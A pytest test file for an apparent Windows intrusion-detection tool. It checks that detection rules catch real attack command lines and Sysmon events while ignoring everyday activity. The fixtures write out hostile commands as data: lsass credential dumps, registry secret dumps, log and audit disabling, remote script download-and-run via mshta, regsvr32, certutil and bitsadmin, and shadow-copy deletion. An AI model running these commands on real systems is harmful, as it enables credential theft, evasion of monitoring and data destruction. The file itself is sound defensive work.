"""Known misuse of Windows' own tools: each rule catches the real attack and leaves everyday commands alone."""
import os
import re

import pytest

from warden.normalize.win_commands import ALL_RULES, COLLECTOR_PREFILTER, RULES, match_command

# Command lines taken from public attack recordings (OTRF Security-Datasets)
ATTACKS = {
    "lsass_dump": r'"C:\Windows\System32\rundll32.exe" C:\windows\System32\comsvcs.dll, MiniDump 600 C:\Windows\Temp\lsass.dmp full',
    "mimikatz": r"ProcessHerpaderping.exe  mimikatz.exe wardog.exe C:\windows\System32\SnippingTool.exe",
    "hive_dump": r'"reg" save HKLM\security\policy\secrets C:\Users\wardog\AppData\Local\Temp\secrets',
    "vss_copy": r"esentutl.exe  /y /vss C:\windows/system32/config/SAM /d C:\ProgramData\SAM",
    "audit_off": r'auditpol.exe /set /category:"Account Logon" /success:disable',
    "eventlog_off": r"REG  ADD HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\EventLog /t REG_DWORD /v Start /d 4",
    "mshta": r"mshta.exe  javascript:a=(GetObject('script:https://raw.githubusercontent.com/x/mshta.sct')).Exec();close();",
    "regsvr32": r'"C:\windows\system32\regsvr32.exe" /s /n /u /i:http://10.10.10.5:8444/launcher.sct scrobj.dll',
    "cmstp": r"cmstp.exe /s C:\Users\wardog\AppData\Local\Temp\T1218.003.inf",
    "mavinject": r"mavinject.exe 1234 /INJECTRUNNING C:\Users\Public\evil.dll",
    "installutil": r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe  /logfile= /LogToConsole=false /u c:\ProgramData\GruntHTTP.dll",
    "msbuild": r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe  C:\Windows\Tasks\pshell.xml",
    "wuauclt": r"C:\Windows\System32\wuauclt.exe  /UpdateDeploymentProvider C:\ProgramData\SimpleInjection.dll /RunHandlerComServer",
    "wmic_xsl": r'wmic process list /FORMAT:"https://example.org/wmicscript.xsl"',
    "wmic_remote": r'wmic /node:WORKSTATION6 process call create "cmd.exe /c calc"',
    "bitsadmin": r"bitsadmin.exe  /transfer /Download /priority Foreground https://example.org/x.md C:\Windows\Temp\x.md",
    "certutil": r"certutil.exe -urlcache -split -f https://example.org/a.exe C:\Users\Public\a.exe",
    "firewall_open": r'netsh  advfirewall firewall add rule name="atomic testing" action=allow dir=in protocol=TCP localport=450',
    "rundll32_userdir": r'rundll32.exe C:\PROGRA~3\DATAUS~1.DLL f8755 4624665222',
    "schtasks_odd": r'schtasks  /Create /f /XML C:\Users\IEUser\AppData\Local\Temp\sduchxll.tmp /TN DataUsageHandlers',
    "cipher_wipe": '"C:\\WINDOWS\\system32\\cipher.exe" /w:C:',
    "firewall_allow_odd": r'netsh advfirewall firewall add rule name="update" dir=in action=allow program="C:\Users\Public\upd.exe"',
    "service_hijack": r'sc  config Fax binPath= "C:\windows\system32\WindowsPowerShell\v1.0\powershell.exe -noexit -c \"write-host x\""',
    "logon_script": r"REG.exe  ADD HKCU\Environment /v UserInitMprLogonScript /t REG_SZ /d C:\Users\wardog\AppData\Local\Temp\art.bat /f",
    "hack_tool": r"Seatbelt.exe  -group=user",
    "psexec": r"PsExec.exe  -accepteula -s cmd.exe",
}

# What a normal home or office (or developer) computer runs every day
EVERYDAY = [
    # Windows Update itself (seen on a real Windows 10)
    r'"C:\Windows\system32\wuauclt.exe" /UpdateDeploymentProvider UpdateDeploymentProvider.dll /ClassId 1fb1d0b0-6b14-4f0c-8c43-8a1e8e2e5f2d /RunHandlerComServer',
    r"C:\Windows\system32\wuauclt.exe /UpdateDeploymentProvider C:\Windows\System32\UpdateDeploymentProvider.dll /ClassId x /RunHandlerComServer",
    r"C:\Windows\system32\rundll32.exe C:\Windows\system32\shell32.dll,SHCreateLocalServerRunDll {9aa46009}",
    r"rundll32.exe C:\Windows\System32\LogiLDA.dll,LogiFetch",
    r"msbuild C:\Users\Goat\source\repos\App\App.csproj /p:Configuration=Release",
    r'"MSBuild.exe" @C:\Users\Goat\AppData\Local\Temp\tmp123.rsp',
    r"reg add HKCU\Software\MyApp /v Theme /d dark /f",
    r"reg query HKLM\Software\Microsoft\Windows\CurrentVersion",
    r"netsh wlan show profiles",
    r"netsh interface ip show config",
    r'netsh advfirewall firewall show rule name=all',
    r"sc config wuauserv start= auto",
    r'sc create MyService binPath= "C:\Program Files\MyApp\service.exe" start= auto',
    r"wmic os get caption",
    r"certutil -hashfile C:\Users\Goat\Downloads\setup.exe SHA256",
    r"vssadmin list shadows",
    r"control.exe /name Microsoft.NetworkAndSharingCenter",
    r"mshta.exe C:\Windows\System32\something.hta",
    r"hh.exe C:\Windows\Help\windows.chm",
    r"wevtutil qe Security /c:5",
    r"auditpol /get /category:*",
    r"python -m pip install requests",
    r"git -c core.quotepath=false status",
]


@pytest.mark.parametrize("key,cmd", ATTACKS.items())
def test_each_rule_catches_its_attack(key, cmd):
    rule = match_command(cmd)
    assert rule is not None and rule.key == key, (key, rule and rule.key)
    assert re.search(COLLECTOR_PREFILTER, cmd.lower()), "the collector would not even send it"


@pytest.mark.parametrize("cmd", EVERYDAY)
def test_everyday_commands_are_left_alone(cmd):
    assert match_command(cmd) is None


def test_every_rule_has_an_attack_sample():
    assert {r.key for r in RULES} - set(ATTACKS) <= {"shadow_create", "rundll32_script", "hh", "control_cpl", "cimprovider"}


def test_collector_uses_the_same_filter():
    ps = open(os.path.join(os.path.dirname(__file__), "..", "..", "collectors", "windows", "Collect-WindowsEvents.ps1"),
              encoding="utf-8").read()
    assert f"$suspicious = '{COLLECTOR_PREFILTER}'" in ps
    assert "'" not in COLLECTOR_PREFILTER     # it sits inside a single-quoted PowerShell string


def test_mitre_knows_every_rule():
    from warden.rag import KnowledgeBase
    kb = KnowledgeBase()
    assert [r.technique for r in ALL_RULES if not kb.technique(r.technique)] == []


# ---------------------------------------------------------------- Sysmon
from warden.normalize import sysmon  # noqa: E402

SYSMON_ATTACKS = [   # (event id, fields, expected rule) from the public recordings
    (10, {"SourceImage": r"C:\Windows\System32\rundll32.exe", "TargetImage": r"C:\Windows\system32\lsass.exe", "GrantedAccess": "0x1FFFFF"}, "lsass_access"),
    (10, {"SourceImage": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "TargetImage": r"C:\Windows\system32\lsass.exe", "GrantedAccess": "0x1010"}, "lsass_access"),
    (11, {"Image": r"C:\Windows\System32\rundll32.exe", "TargetFilename": r"C:\Users\wardog\AppData\Local\Temp\lsass-comsvcs.dmp"}, "lsass_dump_file"),
    (8, {"SourceImage": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "TargetImage": r"C:\Windows\System32\notepad.exe", "StartModule": "-"}, "injection_script_host"),
    (13, {"Image": r"C:\Windows\System32\reg.exe", "TargetObject": r"HKLM\System\CurrentControlSet\Services\EventLog\Start", "Details": "DWORD (0x00000004)"}, "security_off"),
    (12, {"Image": r"C:\Users\Public\payload.exe", "TargetObject": r"HKLM\System\CurrentControlSet\Control\MiniNt"}, "security_off"),
    (13, {"Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "TargetObject": r"HKU\S-1-5-21-1-2-3-1104_Classes\ms-settings\Shell\Open\command\(Default)", "Details": r"C:\Windows\System32\cmd.exe"}, "uac_bypass"),
    (13, {"Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "TargetObject": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Updater", "Details": r'"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -c "iex x"'}, "autorun_added"),
    (17, {"Image": r"C:\TMP\CreateNamedPipe.exe", "PipeName": r"\msagent_fedac123"}, "c2_pipe"),
    (20, {"Name": ' "Updater"', "Type": "Command Line", "Destination": r'"powershell.exe -NonI -W hidden -enc x"'}, "wmi_persistence"),
    (25, {"Image": r"C:\Windows\System32\svchost.exe", "Type": "Image is replaced"}, "process_hollowing"),
    (25, {"Image": r"C:\Windows\Microsoft.NET\Framework\v4.0.30319\RegAsm.exe", "Type": "Image is replaced"}, "process_hollowing"),
    (25, {"Image": r"C:\Users\g\AppData\Local\Temp\upd.exe", "Type": "Image is replaced"}, "process_tampering"),
    # typed in PowerShell, where %TEMP% is not expanded: Windows expands it at sign-in (seen on a real Windows 10)
    (13, {"Image": r"C:\Windows\system32\reg.exe", "TargetObject": r"HKU\S-1-5-21-1-2-3-1001\Software\Microsoft\Windows\CurrentVersion\Run\WardenTest", "Details": r"%TEMP%\test.exe"}, "autorun_added"),
]

SYSMON_EVERYDAY = [
    (10, {"SourceImage": r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.2\MsMpEng.exe", "TargetImage": r"C:\Windows\system32\lsass.exe", "GrantedAccess": "0x1FFFFF"}),
    (10, {"SourceImage": r"C:\WindowsAzure\GuestAgent\CollectGuestLogs.exe", "TargetImage": r"C:\Windows\system32\lsass.exe", "GrantedAccess": "0x1410"}),
    (10, {"SourceImage": r"C:\Windows\System32\taskmgr.exe", "TargetImage": r"C:\Windows\system32\lsass.exe", "GrantedAccess": "0x1400"}),
    (13, {"Image": r"C:\Users\g\AppData\Local\Microsoft\Teams\current\Teams.exe", "TargetObject": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\com.squirrel.Teams.Teams", "Details": r"C:\Users\g\AppData\Local\Microsoft\Teams\Update.exe --processStart Teams.exe"}),
    (13, {"Image": r"C:\Program Files\Zoom\bin\Zoom.exe", "TargetObject": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Zoom", "Details": r'"C:\Program Files\Zoom\bin\Zoom.exe" /background'}),
    (13, {"Image": r"C:\Windows\System32\svchost.exe", "TargetObject": r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Userinit", "Details": "C:\\Windows\\system32\\userinit.exe,"}),
    (13, {"Image": r"C:\Windows\System32\services.exe", "TargetObject": r"HKLM\System\CurrentControlSet\Services\EventLog\Start", "Details": "DWORD (0x00000002)"}),
    (11, {"Image": r"C:\Windows\explorer.exe", "TargetFilename": r"C:\Users\g\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\Notes.lnk"}),
    (17, {"Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "PipeName": r"\PSHost.1323986.9076.DefaultAppDomain.powershell"}),
    (25, {"Image": r"C:\Program Files\Google\Chrome\Application\chrome.exe", "Type": "Image is replaced"}),
    (25, {"Image": r"C:\Windows\System32\svchost.exe", "Type": "Image is locked for access"}),
    # games with anti-cheat, installed outside Program Files (seen on a real PC)
    (25, {"Image": r"C:\Fortnite\Fortnite\FortniteGame\Binaries\Win64\FortniteClient-Win64-Shipping.exe", "Type": "Image is replaced"}),
    (25, {"Image": r"D:\Games\SomeGame\game.exe", "Type": "Image is replaced"}),
]


@pytest.mark.parametrize("eid,d,key", SYSMON_ATTACKS)
def test_sysmon_catches_attacks(eid, d, key):
    hit = sysmon.finding(eid, d)
    assert hit and hit[0] == key
    assert sysmon.keeps(eid, d)


@pytest.mark.parametrize("eid,d", SYSMON_EVERYDAY)
def test_sysmon_leaves_everyday_activity_alone(eid, d):
    assert sysmon.finding(eid, d) is None


def test_collector_reads_sysmon_with_the_same_filters():
    ps = open(os.path.join(os.path.dirname(__file__), "..", "..", "collectors", "windows", "Collect-WindowsEvents.ps1"),
              encoding="utf-8").read()
    for name, value in (("sysmonRegistry", sysmon.COLLECTOR_REGISTRY), ("sysmonFiles", sysmon.COLLECTOR_FILES),
                        ("sysmonPipes", sysmon.COLLECTOR_PIPES)):
        assert f"${name} = '{value}'" in ps and "'" not in value
    for eid, d, _ in SYSMON_ATTACKS:     # the collector's first cut never drops what the rules would catch
        if eid in (12, 13):
            assert re.search(sysmon.COLLECTOR_REGISTRY, d["TargetObject"], re.I)
        if eid == 11:
            assert re.search(sysmon.COLLECTOR_FILES, d["TargetFilename"], re.I)
        if eid in (17, 18):
            assert re.search(sysmon.COLLECTOR_PIPES, d["PipeName"], re.I)


def test_sysmon_password_memory_read_becomes_a_critical_incident(tmp_path):
    from datetime import datetime, timedelta, timezone
    from warden.service import WardenService
    from warden.store import Store
    st = Store(str(tmp_path / "w.db")); st.ensure_tenant("t", "T", plan="growth")
    svc = WardenService(st, use_env_llm=False)
    ts = (datetime.now(timezone.utc) - timedelta(minutes=3)).strftime("%Y-%m-%dT%H:%M:%SZ")
    rec = {"event_id": 10, "computer": "GOATT", "record_id": 7, "ts": ts, "log": "Microsoft-Windows-Sysmon/Operational",
           "data": {"SourceImage": r"C:\Users\Public\x.exe", "TargetImage": r"C:\Windows\system32\lsass.exe",
                    "GrantedAccess": "0x1010", "User": r"GOATT\Goat"}}
    svc.ingest("t", "windows", {"events": [rec]}); svc.analyze("t")
    inc = st.incidents("t")[0]
    assert inc.verdict.severity.value == "critical" and "password memory" in inc.verdict.title
    assert any(r.startswith("Seen: x.exe opened lsass.exe") for r in inc.verdict.reasons)
    assert "T1003.001" in [m.technique_id for m in inc.mitre]


def test_sysmon_autorun_keeps_warden_words_even_with_an_ai(tmp_path):
    """The AI once rewrote this as "An attacker added a program..." with jargon reasons; the rule's text must stay."""
    from datetime import datetime, timedelta, timezone
    from warden.schema import Severity, Verdict
    from warden.service import WardenService
    from warden.store import Store

    class LoudAI:
        name = "groq:test"
        def complete_json(self, system, user):
            return {"severity": "high", "confidence": "high", "title": "Program added to Windows startup for persistence",
                    "summary": "An attacker added a program.", "reasons": ["The detection tags confirm an autorun."],
                    "evidence": [], "next_step": "x"}
    st = Store(str(tmp_path / "w.db")); st.ensure_tenant("t", "T", plan="growth")
    svc = WardenService(st, use_env_llm=False, llm=LoudAI())
    ts = (datetime.now(timezone.utc) - timedelta(minutes=2)).strftime("%Y-%m-%dT%H:%M:%SZ")
    rec = {"event_id": 13, "computer": "GOATT", "record_id": 9, "ts": ts, "log": "Microsoft-Windows-Sysmon/Operational",
           "data": {"Image": r"C:\Windows\system32\reg.exe", "User": r"GOATT\Goat",
                    "TargetObject": r"HKU\S-1-5-21-1-2-3-1001\Software\Microsoft\Windows\CurrentVersion\Run\WardenSysmonTest",
                    "Details": r"C:\Users\Public\warden-test.bat"}}
    svc.ingest("t", "windows", {"events": [rec]}); svc.analyze("t")
    v = st.incidents("t")[0].verdict
    assert v.title == "A program was set to start at every sign-in on GOATT" and v.severity is Severity.high
    assert any("warden-test.bat" in r for r in v.reasons)


def test_windows_setup_filing_built_in_identities_into_groups_is_not_an_alert():
    from warden.normalize import normalize
    def rec(group, gsid, member, by="MINWINPC$"):
        return {"ts": "2026-11-19T03:04:00.0000000Z", "event_id": 4732, "computer": "WINDOWS10", "log": "Security",
                "record_id": hash((group, member)) % 10000,
                "data": {"SubjectUserName": by, "TargetUserName": group, "TargetSid": gsid, "MemberSid": member, "MemberName": "-"}}
    seen = normalize("windows", [rec("IIS_IUSRS", "S-1-5-32-568", "S-1-5-17"), rec("Users", "S-1-5-32-545", "S-1-5-4"),
                                 rec("Users", "S-1-5-32-545", "S-1-5-11")])
    assert {e.severity.value for e in seen} == {"info"}
    # but a real account, or everyone-style groups made administrators, still count
    real = normalize("windows", [rec("Users", "S-1-5-32-545", "S-1-5-21-1-2-3-1001"), rec("Administrators", "S-1-5-32-544", "S-1-5-11", by="WINDOWS10$")])
    assert [e.severity.value for e in real] == ["low", "high"]


def test_anything_windows_setup_does_as_minwinpc_is_the_install():
    from warden.normalize import normalize
    from warden.service import WardenService
    from warden.store import Store
    import tempfile, os
    d = {"SubjectUserName": "MINWINPC$"}
    recs = [{"ts": "2026-11-19T03:04:00.0000000Z", "event_id": 4720, "computer": "WINDOWS10", "log": "Security", "record_id": 1,
             "os_installed": "2026-11-01T00:00:00Z", "data": {**d, "TargetUserName": "vboxuser", "TargetSid": "S-1-5-21-1-2-3-1000"}},
            {"ts": "2026-11-19T03:04:01.0000000Z", "event_id": 4732, "computer": "WINDOWS10", "log": "Security", "record_id": 2,
             "os_installed": "2026-11-01T00:00:00Z", "data": {**d, "TargetUserName": "Users", "TargetSid": "S-1-5-32-545",
                                                            "MemberSid": "S-1-5-21-1-2-3-1000", "MemberName": "-"}}]
    assert all("windows_setup" in e.tags for e in normalize("windows", recs))
    st = Store(os.path.join(tempfile.mkdtemp(), "w.db")); st.ensure_tenant("t", "T", plan="growth")
    svc = WardenService(st, use_env_llm=False)
    svc.ingest("t", "windows", recs); svc.analyze("t")
    titles = [i["title"] for i in svc.incidents("t")]
    assert titles and all(t.startswith("Windows was being installed") for t in titles), titles


def test_collector_sends_process_starts_from_document_programs():
    from warden.normalize.win_commands import COLLECTOR_PARENTS, COLLECTOR_CHILDREN
    ps = open(os.path.join(os.path.dirname(__file__), "..", "..", "collectors", "windows", "Collect-WindowsEvents.ps1"),
              encoding="utf-8").read()
    assert f"$riskyParents = '{COLLECTOR_PARENTS}'" in ps and f"$riskyChildren = '{COLLECTOR_CHILDREN}'" in ps


def test_who_started_a_program_matters():
    from warden.normalize import normalize
    def start(parent, child, cmd):
        return {"ts": "2026-11-21T20:00:00Z", "event_id": 4688, "computer": "PC", "log": "Security", "record_id": hash(parent + child) % 9999,
                "data": {"SubjectUserName": "sara", "ParentProcessName": parent, "NewProcessName": child, "CommandLine": cmd}}
    word = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
    ps = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
    cmd = r"C:\Windows\System32\cmd.exe"
    chrome = r"C:\Program Files\Google\Chrome\Application\chrome.exe"
    hit = normalize("windows", [start(word, ps, "powershell.exe")])
    assert hit and hit[0].severity.value == "high" and "risky_parent" in hit[0].tags
    assert normalize("windows", [start(word, cmd, "cmd.exe /c x.bat")])[0].severity.value == "high"
    assert normalize("windows", [start(chrome, ps, "powershell.exe -nop")])[0].severity.value == "high"
    # browsers start cmd and rundll32 for their own helpers; Explorer starting PowerShell is a person opening it
    assert normalize("windows", [start(chrome, cmd, "cmd.exe /c native-host.bat")]) == []
    assert normalize("windows", [start(r"C:\Windows\explorer.exe", ps, "powershell.exe")]) == []


def test_task_paths_written_with_environment_variables():
    from warden.normalize.windows import service_risk
    assert service_risk(r"%CommonProgramFiles%\Microsoft Shared\ClickToRun\OfficeC2RClient.exe") == "trusted"   # Office (real PC)
    assert service_risk(r"%SystemRoot%\system32\svchost.exe") == "trusted"
    assert service_risk(r"%APPDATA%\x\evil.exe") == "suspicious" and service_risk(r"%TEMP%\a.exe") == "suspicious"


def test_collector_adds_the_signer_of_hooking_programs():
    ps = open(os.path.join(os.path.dirname(__file__), "..", "..", "collectors", "windows", "Collect-WindowsEvents.ps1"),
              encoding="utf-8").read()
    fn = ps[ps.index("function Get-WardenSigner"):]
    fn = fn[:fn.index("\n}\n")]
    assert "Get-AuthenticodeSignature" in fn and '$sig.Status -eq "Valid"' in fn       # only a valid signature counts
    assert '$data["SourceSigner"] = $(if ($signer) { $signer } else { "unsigned" })' in ps and "$e.Id -in 8, 25" in ps
    from warden.normalize import normalize
    ev = normalize("windows", [{"ts": "2026-11-22T10:00:00Z", "event_id": 8, "computer": "PC", "record_id": 1,
                                "log": "Microsoft-Windows-Sysmon/Operational",
                                "data": {"SourceImage": r"C:\Users\x\AppData\Local\G\g.exe", "TargetImage": r"C:\Windows\System32\sihost.exe",
                                         "StartModule": "-", "SourceSigner": "Contoso Games Ltd"}}])
    assert ev[0].raw["signer"] == "Contoso Games Ltd" and "building_block" in ev[0].tags


def test_quoted_program_paths_and_odd_firewall_allows():
    from warden.normalize.win_commands import match_command as m
    q = '"c:\\windows\\system32\\netsh.exe" advfirewall firewall add rule name=x dir=in action=allow program=c:\\program files\\x\\x.exe'
    assert m(q).key == "firewall_open"                      # the quotes used to hide it
    assert m('netsh advfirewall firewall add rule name=x dir=in action=allow program=c:\\users\\bob\\appdata\\local\\temp\\rat.exe').key == "firewall_allow_odd"
    assert m('netsh advfirewall firewall add rule name=zoom dir=in action=allow program="c:\\program files\\zoom\\zoom.exe"').key == "firewall_open"
    assert m('wevtutil  set-log security /logfilename:"c:\\windows\\system32\\winevt\\x.evtx"').key == "eventlog_off"



def test_a_normal_backup_task_is_not_an_odd_place():
    from warden.normalize.win_commands import match_command as m
    assert m('"c:\\windows\\system32\\schtasks.exe" /create /tn "nightly backup" /tr "cmd /c robocopy '
             'c:\\users\\public\\documents c:\\users\\public\\backup /mir" /sc daily /st 23:00') is None
    assert m('schtasks /create /tn backup /tr "powershell -file c:\\scripts\\backup.ps1" /sc daily') is None
    assert m('schtasks /create /tn upd /tr c:\\users\\bob\\appdata\\roaming\\upd.exe /sc onlogon').key == "schtasks_odd"



def test_full_quoted_paths_and_double_spaces_do_not_hide_ransomware_steps():
    from warden.normalize import normalize
    from warden.schema import Severity
    def ev(cmd):
        rec = {"event_id": 4688, "computer": "PC", "record_id": 1, "ts": "2026-11-22T10:00:00Z", "log": "Security",
               "data": {"NewProcessName": "C:\\Windows\\System32\\x.exe", "CommandLine": cmd, "SubjectUserName": "bob"}}
        return list(normalize("windows", {"events": [rec]}))
    assert ev('"C:\\Windows\\system32\\vssadmin.exe"  delete   shadows /all /quiet')[0].severity is Severity.critical
    assert ev('vssadmin  delete shadows /all')[0].severity is Severity.critical
    assert ev('"C:\\WINDOWS\\system32\\cipher.exe" /w:C:\\')[0].severity is Severity.high
